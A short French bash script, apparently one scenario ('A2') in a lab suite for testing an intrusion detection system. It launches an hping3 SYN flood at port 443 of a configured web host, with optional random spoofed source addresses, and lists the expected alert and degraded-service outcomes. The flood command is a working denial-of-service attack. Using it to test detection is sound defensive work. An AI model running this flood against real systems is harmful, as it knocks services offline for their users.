#!/usr/bin/env bash
# A2 – Inondation SYN (option : adresse usurpée).
# Lancer depuis : Attaquant, en root.  Outil : hping3.
# Variables : DUREE (s, défaut 5), PPS (paquets/s, défaut 1000), SPOOF=1 pour --rand-source
# Attendu A : service dégradé.
# Attendu B : alerte (sid 1000002, seuil 500 SYN/s), SANS quarantaine ; le client légitime n'est pas isolé.
source "$(dirname "$0")/../config.sh"
avertissement
[ "$(id -u)" -eq 0 ] || { echo "Lancer en root (sudo)." >&2; exit 2; }
DUREE="${DUREE:-5}"; PPS="${PPS:-1000}"
OPT=""; [ "${SPOOF:-0}" = "1" ] && OPT="--rand-source"
hping3 -S -p 443 -i u$((1000000 / PPS)) -c $((DUREE * PPS)) $OPT "$WEB"
